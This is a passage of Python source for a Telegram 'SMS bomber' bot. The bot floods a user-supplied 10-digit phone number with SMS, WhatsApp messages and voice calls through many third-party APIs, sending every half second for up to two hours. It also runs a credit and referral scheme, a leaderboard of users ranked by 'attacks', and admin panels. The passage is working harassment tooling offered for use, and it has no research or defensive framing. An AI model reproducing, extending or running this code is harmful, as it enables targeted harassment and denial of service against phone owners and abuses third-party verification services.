                continue

    async def _bomb_messages(
        self,
        session: aiohttp.ClientSession,
        sms_apis: List[Dict],
        wa_apis: List[Dict],
        phone: str,
        bomb_id: str,
        stop_event: threading.Event,
        start_time: float,
    ):
        total_sms = len(sms_apis)
        total_wa = len(wa_apis)
        total_msg = total_sms + total_wa
        max_duration = 7200
        while not stop_event.is_set() and (time.time() - start_time) < max_duration:
            try:
                tasks = [self.send_request(session, api, phone) for api in sms_apis]
                tasks.extend(self.send_request(session, api, phone) for api in wa_apis)

                if tasks:
                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    successful = sum(1 for r in results if isinstance(r, int) and r < 400)
                    if successful > 0 and total_msg > 0:
                        sms_count = int(successful * (total_sms / total_msg)) if total_sms else 0
                        wa_count = successful - sms_count
                        with self.stats_lock:
                            update_bomb_stats(bomb_id, sms=sms_count, whatsapp=wa_count)
                await asyncio.sleep(0.5)
            except Exception:
                continue

    async def bomb_number(self, phone: str, bomb_id: str, user_id: int, mode: str = "all"):
        stop_event = threading.Event()
        self.stop_events[user_id] = stop_event

        mode_apis = {
            "all": {"sms": SMS_APIS, "whatsapp": WHATSAPP_APIS, "voice": VOICE_APIS},
            "sms": {"sms": SMS_APIS, "whatsapp": [], "voice": []},
            "whatsapp": {"sms": [], "whatsapp": WHATSAPP_APIS, "voice": []},
            "voice": {"sms": [], "whatsapp": [], "voice": VOICE_APIS},
        }
        selected = mode_apis.get(mode, mode_apis["all"])

        connector = aiohttp.TCPConnector(limit=100, limit_per_host=10)
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = []
            start_time = time.time()

            if selected["voice"]:
                tasks.append(self._bomb_voice(session, selected["voice"], phone, bomb_id, stop_event, start_time))
            if selected["sms"] or selected["whatsapp"]:
                tasks.append(
                    self._bomb_messages(session, selected["sms"], selected["whatsapp"], phone, bomb_id, stop_event, start_time)
                )

            if tasks:
                await asyncio.gather(*tasks)

        self.stop_events.pop(user_id, None)
        end_bomb(bomb_id)


# ==================== OPEN PORT HTTP SERVER ====================
def start_http_server():
    """Run an open-port HTTP server on 0.0.0.0:$PORT for cloud health checks."""
    port = int(os.environ.get("PORT", "8000"))

    async def health_handler(request):
        return web.json_response({"status": "ok", "bot": "running"})

    async def run_server():
        app = web.Application()
        app.router.add_get("/", health_handler)
        app.router.add_get("/health", health_handler)

        runner = web.AppRunner(app)
        await runner.setup()
        site = web.TCPSite(runner, "0.0.0.0", port)
        await site.start()
        print(f"🌐 Open HTTP port active on 0.0.0.0:{port}")

        while True:
            await asyncio.sleep(3600)

    def thread_target():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(run_server())
        except Exception as e:
            print(f"⚠️ HTTP server error: {e}")

    threading.Thread(target=thread_target, daemon=True).start()


# ==================== TELEGRAM BOT ====================
bot = TeleBot(BOT_TOKEN)
bomber = SMSBomber()

active_sessions: Dict[int, dict] = {}
bomb_modes: Dict[int, str] = {}


def escape_md(text: Optional[str]) -> str:
    """Escape Telegram legacy Markdown special characters safely."""
    if not text:
        return ""
    s = str(text)
    for ch in ("\\", "_", "*", "`", "["):
        s = s.replace(ch, f"\\{ch}")
    return s


def safe_send_message(chat_id: int, text: str, parse_mode: Optional[str] = "Markdown", reply_markup=None):
    """Send message safely with plain-text fallback on Markdown entity parse errors."""
    try:
        return bot.send_message(chat_id, text, parse_mode=parse_mode, reply_markup=reply_markup)
    except Exception as e:
        if parse_mode and "can't parse entities" in str(e).lower():
            return bot.send_message(chat_id, text, parse_mode=None, reply_markup=reply_markup)
        raise


def safe_edit_message_text(text: str, chat_id: int, message_id: int, parse_mode: Optional[str] = "Markdown", reply_markup=None):
    """Edit message text safely with plain-text fallback on Markdown entity parse errors."""
    try:
        return bot.edit_message_text(text, chat_id, message_id, parse_mode=parse_mode, reply_markup=reply_markup)
    except Exception as e:
        if parse_mode and "can't parse entities" in str(e).lower():
            return bot.edit_message_text(text, chat_id, message_id, parse_mode=None, reply_markup=reply_markup)
        raise


def check_channel_membership(user_id: int) -> bool:
    """Check if user is member/admin/creator of channel."""
    try:
        member = bot.get_chat_member(CHANNEL_ID, user_id)
        return member.status in ("member", "administrator", "creator")
    except Exception:
        return False


def format_time(seconds: int) -> str:
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    return f"{h:02d}:{m:02d}:{s:02d}"


def create_progress_bar(percentage: float, length: int = 10) -> str:
    clamped = max(0, min(100, int(percentage)))
    filled = int(length * clamped / 100)
    empty = length - filled
    return "🟩" * filled + "⬜" * empty


def get_user_stats(user_id: int) -> Optional[Dict]:
    user = get_user(user_id)
    if not user or bombs_col is None or referrals_col is None:
        return None

    try:
        uid = int(user_id)
        total_bombs = bombs_col.count_documents({"user_id": uid})
        successful_refs = referrals_col.count_documents({"referrer_id": uid, "credit_claimed": True})
        pending_refs = referrals_col.count_documents({"referrer_id": uid, "credit_claimed": False})

        agg = list(bombs_col.aggregate([
            {"$match": {"user_id": uid}},
            {
                "$group": {
                    "_id": None,
                    "total_sms": {"$sum": {"$ifNull": ["$sms_sent", 0]}},
                    "total_calls": {"$sum": {"$ifNull": ["$calls_made", 0]}},
                    "total_whatsapp": {"$sum": {"$ifNull": ["$whatsapp_sent", 0]}},
                }
            },
        ]))

        totals = agg[0] if agg else {"total_sms": 0, "total_calls": 0, "total_whatsapp": 0}
        join_dt = user.get("join_date")
        join_str = join_dt.strftime("%Y-%m-%d") if isinstance(join_dt, datetime) else str(join_dt or "").split()[0]

        return {
            "credits": user.get("credits", 0),
            "total_bombs": total_bombs,
            "successful_refs": successful_refs,
            "pending_refs": pending_refs,
            "join_date": join_str,
            "total_sms": totals.get("total_sms", 0),
            "total_calls": totals.get("total_calls", 0),
            "total_whatsapp": totals.get("total_whatsapp", 0),
        }
    except Exception:
        return None


def get_referral_link(user_id: int) -> str:
    try:
        bot_username = bot.get_me().username
    except Exception:
        bot_username = "bot"
    return f"https://t.me/{bot_username}?start=ref{user_id}"


# ==================== COMMAND HANDLERS ====================
@bot.message_handler(commands=["start"])
def handle_start(message):
    user_id = message.from_user.id
    username = message.from_user.username or ""
    first_name = message.from_user.first_name or ""
    last_name = message.from_user.last_name or ""

    referred_by = None
    parts = (message.text or "").split()
    if len(parts) > 1 and parts[1].startswith("ref"):
        try:
            ref_candidate = int(parts[1][3:])
            if ref_candidate != user_id and get_user(ref_candidate):
                referred_by = ref_candidate
                add_referral(referred_by, user_id)
        except (ValueError, IndexError):
            pass

    create_user(user_id, username, first_name, last_name, referred_by)

    if not check_channel_membership(user_id):
        keyboard = InlineKeyboardMarkup()
        keyboard.add(InlineKeyboardButton("✅ Join Channel", url=f"https://t.me/{CHANNEL_ID.lstrip('@')}"))
        keyboard.add(InlineKeyboardButton("✅ I've Joined", callback_data="check_membership"))

        safe_send_message(
            message.chat.id,
            f"👋 Welcome *{escape_md(first_name)}* to {escape_md(BRAND_NAME)}!\n\n"
            f"📢 To use this bot, please join our channel first:\n"
            f"`{escape_md(CHANNEL_ID)}`\n\n"
            f"After joining, click *I've Joined* button below.\n\n"
            f"👨‍💻 Developer: {escape_md(DEV_NAME)}",
            parse_mode="Markdown",
            reply_markup=keyboard,
        )

        for admin_id in ADMIN_IDS:
            try:
                safe_send_message(
                    admin_id,
                    f"🆕 New user started bot:\n"
                    f"👤 Name: {escape_md(first_name)} {escape_md(last_name)}\n"
                    f"📱 Username: @{escape_md(username)}\n"
                    f"🆔 ID: `{user_id}`\n"
                    f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                    parse_mode="Markdown",
                )
            except Exception:
                pass
    else:
        approve_user(user_id)
        show_main_menu(message)


@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def handle_membership_check(call):
    user_id = call.from_user.id
    if check_channel_membership(user_id):
        approve_user(user_id)
        bot.answer_callback_query(call.id, "✅ Verified! Welcome!")
        show_main_menu(call.message)
    else:
        bot.answer_callback_query(call.id, "❌ Please join the channel first!")


def show_main_menu(message):
    user_id = message.from_user.id
    user = get_user(user_id)

    if not user or not user.get("is_approved"):
        handle_start(message)
        return

    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💣 Start Bombing", callback_data="start_bombing"),
        InlineKeyboardButton("🛑 Stop Bombing", callback_data="stop_bombing"),
    )
    keyboard.add(
        InlineKeyboardButton("📊 Profile", callback_data="profile"),
        InlineKeyboardButton("📈 Referral", callback_data="referral"),
    )
    keyboard.add(
        InlineKeyboardButton("🆘 Help", callback_data="help"),
        InlineKeyboardButton("📞 Contact Admin", callback_data="contact_admin"),
    )
    keyboard.add(
        InlineKeyboardButton("🏆 Leaderboard", callback_data="leaderboard"),
    )

    if user_id in ADMIN_IDS:
        keyboard.add(InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel"))

    active_count = sum(1 for s in active_sessions.values() if s.get("is_active"))
    credits_val = user.get("credits", 0)

    safe_send_message(
        message.chat.id,
        f"🔥 {escape_md(BRAND_NAME)} 🚀\n\n"
        f"👤 User: {escape_md(message.from_user.first_name)}\n"
        f"🆔 ID: `{user_id}`\n"
        f"💎 Credits: *{credits_val}*\n\n"
        f"*Powerful Features:*\n"
        f"• {len(ALL_APIS)}+ APIs for maximum impact\n"
        f"• Multi-mode: SMS, WhatsApp, Voice\n"
        f"• 2 hours duration\n"
        f"• Real-time tracking\n"
        f"• Active bombs: {active_count}\n\n"
        f"*Available Commands:*\n"
        f"• /start - Restart bot\n"
        f"• /profile - Your stats\n"
        f"• /refer - Get referral link\n"
        f"• /credits - Check credits\n"
        f"• /help - Show help\n\n"
        f"👨‍💻 Developer: {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )


@bot.callback_query_handler(func=lambda call: call.data == "start_bombing")
def handle_start_bombing(call):
    user_id = call.from_user.id
    user = get_user(user_id)

    if not user:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return

    if user.get("credits", 0) <= 0:
        bot.answer_callback_query(call.id, "❌ Not enough credits! Use /refer to get more.")
        return

    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💥 All Out", callback_data="mode_all"),
        InlineKeyboardButton("📱 SMS Only", callback_data="mode_sms"),
        InlineKeyboardButton("💬 WhatsApp Only", callback_data="mode_whatsapp"),
        InlineKeyboardButton("📞 Voice Only", callback_data="mode_voice"),
    )
    keyboard.add(InlineKeyboardButton("❌ Cancel", callback_data="cancel_bombing"))

    safe_send_message(
        call.message.chat.id,
        f"⚙️ *Select Bombing Mode* — {escape_md(BRAND_NAME)}\n\n"
        "• All Out: SMS + WhatsApp + Voice\n"
        "• SMS Only: SMS APIs\n"
        "• WhatsApp Only: WhatsApp APIs\n"
        "• Voice Only: Voice call APIs\n\n"
        "Choose wisely, 1 credit will be deducted once started.",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data.startswith("mode_"))
def handle_mode_selection(call):
    user_id = call.from_user.id
    mode = call.data.split("_", 1)[1]
    bomb_modes[user_id] = mode

    msg = safe_send_message(
        call.message.chat.id,
        f"📞 *Enter Target Number*\n\n"
        f"Selected mode: *{escape_md(mode.upper())}*\n"
        f"Send me the 10-digit phone number (without +91)\n"
        f"Example: `9876543210`\n\n"
        f"Type /cancel to abort\n\n"
        f"{escape_md(BRAND_NAME)} — {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
    )
    bot.register_next_step_handler(msg, process_target_number)
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "cancel_bombing")
def handle_cancel_bombing(call):
    bot.answer_callback_query(call.id, "❌ Cancelled.")
    safe_send_message(call.message.chat.id, f"❌ Bombing cancelled. — {escape_md(BRAND_NAME)}", parse_mode="Markdown")


def process_target_number(message):
    if message.text == "/cancel":
        safe_send_message(message.chat.id, "❌ Bombing cancelled.")
        return

    phone = (message.text or "").strip()
    if not phone.isdigit() or len(phone) != 10:
        msg = safe_send_message(
            message.chat.id,
            "❌ Invalid phone number! Please send a valid 10-digit number.\n"
            "Example: `9876543210`",
            parse_mode="Markdown",
        )
        bot.register_next_step_handler(msg, process_target_number)
        return

    user_id = message.from_user.id
    user = get_user(user_id)
    current_credits = user.get("credits", 0) if user else 0
    if current_credits <= 0:
        safe_send_message(message.chat.id, "❌ Not enough credits!")
        return

    update_user_credits(user_id, -1)
    mode = bomb_modes.get(user_id, "all")
    start_bombing(user_id, phone, message.chat.id, mode)

    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("🛑 STOP BOMBING", callback_data=f"stop_{user_id}"))

    safe_send_message(
        message.chat.id,
        f"💥 *SESSION STARTED!*\n\n"
        f"🎯 Target: `{phone}`\n"
        f"⚙️ Mode: *{escape_md(mode.upper())}*\n"
        f"⏰ Duration: 2 hours\n"
        f"💎 Credits left: *{max(0, current_credits - 1)}*\n"
        f"⚡ Speed: Voice=Fast | SMS/WA=0.5s\n\n"
        f"📊 *Active APIs:*\n"
        f"• SMS: {len(SMS_APIS)} APIs\n"
        f"• WhatsApp: {len(WHATSAPP_APIS)} APIs\n"
        f"• Voice: {len(VOICE_APIS)} APIs\n\n"
        f"🔄 Running in progress...\n"
        f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )


def start_bombing(user_id: int, phone: str, chat_id: int, mode: str):
    bomb_id = add_bomb_record(user_id, phone)

    active_sessions[user_id] = {
        "bomb_id": bomb_id,
        "chat_id": chat_id,
        "start_time": time.time(),
        "phone": phone,
        "is_active": True,
        "mode": mode,
    }

    def run_bombing():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(bomber.bomb_number(phone, bomb_id, user_id, mode))
        finally:
            loop.close()
            if user_id in active_sessions:
                active_sessions[user_id]["is_active"] = False

    threading.Thread(target=run_bombing, daemon=True).start()

    for admin_id in ADMIN_IDS:
        try:
            user_info = get_user(user_id)
            uname = user_info.get("username", "Unknown") if user_info else "Unknown"
            fname = user_info.get("first_name", "Unknown") if user_info else "Unknown"
            safe_send_message(
                admin_id,
                f"🚨 *NEW SESSION STARTED*\n\n"
                f"👤 User: {escape_md(fname)} (@{escape_md(uname)})\n"
                f"🆔 ID: `{user_id}`\n"
                f"🎯 Target: `{phone}`\n"
                f"⚙️ Mode: {escape_md(mode.upper())}\n"
                f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
                parse_mode="Markdown",
            )
        except Exception:
            pass

    threading.Thread(target=send_progress_updates, args=(user_id, chat_id, phone, bomb_id, mode), daemon=True).start()


def send_progress_updates(user_id: int, chat_id: int, phone: str, bomb_id: str, mode: str):
    start_time = time.time()
    max_duration = 2 * 3600
    update_interval = 5
    message_id = None

    for _ in range(max_duration // update_interval):
        if user_id not in active_sessions or not active_sessions[user_id].get("is_active"):
            break

        elapsed = time.time() - start_time
        remaining = max_duration - elapsed
        if remaining <= 0:
            break

        percentage = (elapsed / max_duration) * 100
        progress_bar = create_progress_bar(percentage)
        stats_doc = get_bomb_stats(bomb_id)

        if stats_doc:
            sms = stats_doc.get("sms_sent", 0)
            calls = stats_doc.get("calls_made", 0)
            whatsapp = stats_doc.get("whatsapp_sent", 0)
            sms_rate = int(sms / elapsed) if elapsed > 0 else 0
            call_rate = int(calls / elapsed) if elapsed > 0 else 0
            whatsapp_rate = int(whatsapp / elapsed) if elapsed > 0 else 0

            mode_label = {
                "all": "SMS + WhatsApp + Voice",
                "sms": "SMS Only",
                "whatsapp": "WhatsApp Only",
                "voice": "Voice Only",
            }.get(mode, "All")

            msg_text = (
                f"💥 *SESSION IN PROGRESS*\n\n"
                f"🎯 Target: `{phone}`\n"
                f"⚙️ Mode: {escape_md(mode_label)}\n"
                f"⏰ Time left: {format_time(int(remaining))}\n"
                f"📊 Progress: {progress_bar} {percentage:.1f}%\n\n"
                f"📈 *Statistics:*\n"
                f"• 📱 SMS Sent: {sms:,}\n"
                f"• 📞 Calls Made: {calls:,}\n"
                f"• 💬 WhatsApp: {whatsapp:,}\n\n"
                f"⚡ *Current Rate:*\n"
                f"• {sms_rate} SMS/sec\n"
                f"• {whatsapp_rate} WhatsApp/sec\n"
                f"• {call_rate} Calls/sec\n\n"
                f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}"
            )

            try:
                if message_id is None:
                    msg = safe_send_message(chat_id, msg_text, parse_mode="Markdown")
                    message_id = msg.message_id
                else:
                    safe_edit_message_text(msg_text, chat_id, message_id, parse_mode="Markdown")
            except Exception:
                pass

        time.sleep(update_interval)

    if user_id in active_sessions and active_sessions[user_id].get("is_active"):
        final_doc = get_bomb_stats(bomb_id)
        if final_doc:
            sms = final_doc.get("sms_sent", 0)
            calls = final_doc.get("calls_made", 0)
            whatsapp = final_doc.get("whatsapp_sent", 0)
            total_attacks = sms + calls + whatsapp
            try:
                safe_send_message(
                    chat_id,
                    f"✅ *SESSION COMPLETED*\n\n"
                    f"🎯 Target: `{phone}`\n"
                    f"⏰ Duration: 2 hours\n"
                    f"📊 Total Attacks: *{total_attacks:,}*\n"
                    f"• SMS: {sms:,}\n"
                    f"• Calls: {calls:,}\n"
                    f"• WhatsApp: {whatsapp:,}\n\n"
                    f"💎 Credits used: 1\n"
                    f"Check /profile for detailed stats.\n\n"
                    f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
                    parse_mode="Markdown",
                )
            except Exception:
                pass
        if user_id in bomber.stop_events:
            bomber.stop_events[user_id].set()
        active_sessions[user_id]["is_active"] = False


@bot.callback_query_handler(func=lambda call: call.data == "stop_bombing")
def handle_stop_menu_button(call):
    user_id = call.from_user.id
    if user_id in bomber.stop_events:
        bomber.stop_events[user_id].set()
        bot.answer_callback_query(call.id, "✅ Stopped!")
        safe_send_message(call.message.chat.id, f"🛑 Session stopped. — {escape_md(BRAND_NAME)}", parse_mode="Markdown")
    else:
        bot.answer_callback_query(call.id, "❌ No active session!")


@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_"))
def handle_stop_bombing(call):
    try:
        user_id = int(call.data.split("_", 1)[1])
        if user_id in bomber.stop_events:
            bomber.stop_events[user_id].set()
            bot.answer_callback_query(call.id, "✅ Stopped!")
            safe_send_message(call.message.chat.id, f"🛑 Session stopped. — {escape_md(BRAND_NAME)}", parse_mode="Markdown")
        else:
            bot.answer_callback_query(call.id, "❌ No active session!")
    except Exception:
        bot.answer_callback_query(call.id, "❌ Error stopping session!")


@bot.callback_query_handler(func=lambda call: call.data == "profile")
def handle_profile(call):
    user_id = call.from_user.id
    stats = get_user_stats(user_id)
    if not stats:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return

    total_attacks = stats["total_sms"] + stats["total_calls"] + stats["total_whatsapp"]
    safe_send_message(
        call.message.chat.id,
        f"📊 *YOUR PROFILE*\n\n"
        f"👤 User ID: `{user_id}`\n"
        f"💎 Credits: *{stats['credits']}*\n"
        f"💣 Total Sessions: *{stats['total_bombs']}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n\n"
        f"📈 *Detailed Stats:*\n"
        f"• SMS Sent: {stats['total_sms']:,}\n"
        f"• Calls Made: {stats['total_calls']:,}\n"
        f"• WhatsApp: {stats['total_whatsapp']:,}\n\n"
        f"📥 *Referral System:*\n"
        f"• Successful: {stats['successful_refs']}\n"
        f"• Pending: {stats['pending_refs']}\n"
        f"📅 Joined: {escape_md(stats['join_date'])}\n\n"
        f"*Get More Credits:*\n"
        f"Use /refer to get your referral link\n\n"
        f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "referral")
def handle_referral(call):
    user_id = call.from_user.id
    ref_link = get_referral_link(user_id)

    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20bot!"))
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))

    safe_send_message(
        call.message.chat.id,
        f"📈 *REFERRAL SYSTEM*\n\n"
        f"🔗 Your referral link:\n`{escape_md(ref_link)}`\n\n"
        f"*How it works:*\n"
        f"1. Share your link with friends\n"
        f"2. When they join using your link\n"
        f"3. You get *1 credit* automatically\n"
        f"4. They get 2 starting credits\n\n"
        f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "leaderboard")
def handle_leaderboard(call):
    if bombs_col is None or users_col is None:
        bot.answer_callback_query(call.id, "❌ Database unavailable!")
        return

    pipeline = [
        {
            "$group": {
                "_id": "$user_id",
                "total": {
                    "$sum": {
                        "$add": [
                            {"$ifNull": ["$sms_sent", 0]},
                            {"$ifNull": ["$calls_made", 0]},
                            {"$ifNull": ["$whatsapp_sent", 0]},
                        ]
                    }
                },
            }
        },
        {"$sort": {"total": -1}},
        {"$limit": 10},
    ]
    top = list(bombs_col.aggregate(pipeline))
    if not top:
        safe_send_message(call.message.chat.id, f"No data yet. — {escape_md(BRAND_NAME)}", parse_mode="Markdown")
        bot.answer_callback_query(call.id)
        return

    medals = ["🥇", "🥈", "🥉"]
    msg = f"🏆 *LEADERBOARD — TOP USERS* ({escape_md(BRAND_NAME)})\n\n"
    for idx, item in enumerate(top, 1):
        uid = item["_id"]
        total = item.get("total", 0)
        u = get_user(uid)
        name = escape_md((u.get("first_name") if u else None) or f"User {uid}")
        uname = u.get("username") if u else ""
        ud = f"@{escape_md(uname)}" if uname else ""
        medal = medals[idx - 1] if idx <= 3 else f"{idx}."
        msg += f"{medal} {name} {ud}\n   Attacks: {total:,}\n\n"

    safe_send_message(call.message.chat.id, msg, parse_mode="Markdown")
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "help")
def handle_help(call):
    safe_send_message(
        call.message.chat.id,
        f"🆘 *HELP & GUIDE* — {escape_md(BRAND_NAME)}\n\n"
        f"*Commands:*\n"
        f"/start - Start bot\n"
        f"/profile - Your stats\n"
        f"/refer - Referral link\n"
        f"/credits - Check credits\n"
        f"/help - This message\n\n"
        f"👨‍💻 Developer: {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "contact_admin")
def handle_contact_admin(call):
    safe_send_message(
        call.message.chat.id,
        f"📞 *CONTACT ADMIN*\n\n"
        f"*Admin:* {escape_md(OWNER_USERNAME)}\n"
        f"Response usually within 24 hours.\n\n"
        f"{escape_md(BRAND_NAME)} | {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_panel")
def handle_admin_panel(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return

    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats"),
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
    )
    keyboard.add(
        InlineKeyboardButton("➕ Add Credits", callback_data="admin_add_credits"),
        InlineKeyboardButton("➖ Remove Credits", callback_data="admin_remove_credits"),
    )
    keyboard.add(
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("📈 Referrals", callback_data="admin_referrals"),
    )
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))

    safe_send_message(
        call.message.chat.id,
        f"👑 *ADMIN PANEL* — {escape_md(BRAND_NAME)}\n\nSelect an option below:",
        parse_mode="Markdown",
        reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_stats")
def handle_admin_stats(call):
    if users_col is None or bombs_col is None:
        bot.answer_callback_query(call.id, "❌ Database unavailable!")
        return

    total_users = users_col.count_documents({})
    start_of_today = datetime.utcnow().replace(hour=0, minute=0, second=0, microsecond=0)
    new_today = users_col.count_documents({"join_date": {"$gte": start_of_today}})
    total_bombs = bombs_col.count_documents({})
    active_bombs = bombs_col.count_documents({"is_active": True})

    cred_agg = list(users_col.aggregate([{"$group": {"_id": None, "total": {"$sum": {"$ifNull": ["$credits", 0]}}}}]))
    total_credits = cred_agg[0]["total"] if cred_agg else 0

    atk_agg = list(bombs_col.aggregate([
        {
            "$group": {
                "_id": None,
                "total": {
                    "$sum": {
                        "$add": [
                            {"$ifNull": ["$sms_sent", 0]},
                            {"$ifNull": ["$calls_made", 0]},
                            {"$ifNull": ["$whatsapp_sent", 0]},
                        ]
                    }
                },
            }
        }
    ]))
    total_attacks = atk_agg[0]["total"] if atk_agg else 0

    safe_send_message(
        call.message.chat.id,
        f"📊 *ADMIN STATISTICS* — {escape_md(BRAND_NAME)}\n\n"
        f"👥 Total Users: *{total_users}*\n"
        f"🆕 New Today: *{new_today}*\n"
        f"💣 Total Sessions: *{total_bombs}*\n"
        f"⚡ Active Sessions: *{active_bombs}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n"
        f"💎 Total Credits: *{total_credits}*\n"
        f"📢 Channel: `{escape_md(CHANNEL_ID)}`\n"
        f"👨‍💻 Developer: {escape_md(DEV_NAME)}",
        parse_mode="Markdown",
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_broadcast")
def handle_admin_broadcast(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = safe_send_message(
        call.message.chat.id,
        f"📢 *SEND BROADCAST MESSAGE* — {escape_md(BRAND_NAME)}\n\nSend message or /cancel.",
        parse_mode="Markdown",
    )
    bot.register_next_step_handler(msg, process_broadcast)
    bot.answer_callback_query(call.id)


def process_broadcast(message):
    if message.text == "/cancel":
        safe_send_message(message.chat.id, "❌ Broadcast cancelled.")
        return

    users = [u.get("user_id") for u in get_all_users() if u.get("user_id") is not None]
    total = len(users)
    ok = 0
    fail = 0
    safe_send_message(message.chat.id, f"📤 Broadcasting to {total} users...")

    for uid in users:
        try:
            bot.copy_message(uid, message.chat.id, message.message_id)
            ok += 1
        except Exception:
            fail += 1
        time.sleep(0.05)

    rate = (ok / total * 100) if total else 0.0
    safe_send_message(
        message.chat.id,
        f"✅ *BROADCAST COMPLETE*\n\n📤 Sent: *{ok}*\n❌ Failed: *{fail}*\n📊 Rate: *{rate:.1f}%*",
        parse_mode="Markdown",
    )


@bot.callback_query_handler(func=lambda call: call.data == "admin_add_credits")
def handle_admin_add_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = safe_send_message(
        call.message.chat.id,
        f"➕ *ADD CREDITS* — {escape_md(BRAND_NAME)}\n\nSend `user_id amount` (e.g. `123456789 5`) or /cancel.",
        parse_mode="Markdown",
    )
    bot.register_next_step_handler(msg, process_add_credits)
    bot.answer_callback_query(call.id)


def process_add_credits(message):
    if message.text == "/cancel":
        safe_send_message(message.chat.id, "❌ Cancelled.")
        return
    try:
        uid_str, amt_str = (message.text or "").split()[:2]
        uid, amt = int(uid_str), int(amt_str)
        update_user_credits(uid, amt)
        u = get_user(uid)
        try:
            safe_send_message(
                uid,
                f"🎉 Admin added *{amt} credits*! Total: *{u.get('credits', 0) if u else 0}*",
                parse_mode="Markdown",
            )
        except Exception:
            pass
        safe_send_message(message.chat.id, f"✅ Added *{amt}* credits to `{uid}`", parse_mode="Markdown")
    except Exception as e:
        safe_send_message(message.chat.id, f"❌ Error: {escape_md(str(e))}", parse_mode="Markdown")


@bot.callback_query_handler(func=lambda call: call.data == "admin_remove_credits")
def handle_admin_remove_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = safe_send_message(
        call.message.chat.id,
        f"➖ *REMOVE CREDITS* — {escape_md(BRAND_NAME)}\n\nSend `user_id amount` (e.g. `123456789 2`) or /cancel.",
        parse_mode="Markdown",
    )
    bot.register_next_step_handler(msg, process_remove_credits)
    bot.answer_callback_query(call.id)


def process_remove_credits(message):
    if message.text == "/cancel":
        safe_send_message(message.chat.id, "❌ Cancelled.")
        return
    try:
        uid_str, amt_str = (message.text or "").split()[:2]
        uid, amt = int(uid_str), int(amt_str)
        update_user_credits(uid, -amt)
        u = get_user(uid)
        try:
            safe_send_message(
                uid,
                f"⚠️ Admin removed *{amt} credits*. Total: *{u.get('credits', 0) if u else 0}*",
                parse_mode="Markdown",
            )
        except Exception:
            pass
        safe_send_message(message.chat.id, f"✅ Removed *{amt}* credits from `{uid}`", parse_mode="Markdown")
    except Exception as e:
        safe_send_message(message.chat.id, f"❌ Error: {escape_md(str(e))}", parse_mode="Markdown")


@bot.callback_query_handler(func=lambda call: call.data == "admin_users")
def handle_admin_users(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    users = get_all_users()
    if not users:
        safe_send_message(call.message.chat.id, "❌ No users found!")
        bot.answer_callback_query(call.id)
        return

    msg = f"👥 *ALL USERS* — {escape_md(BRAND_NAME)}\n\n"
    for i, u in enumerate(users[:50], 1):
        uid = u.get("user_id")
        fname = escape_md(u.get("first_name") or "User")
        uname = u.get("username")
        ud = f"@{escape_md(uname)}" if uname else "No username"
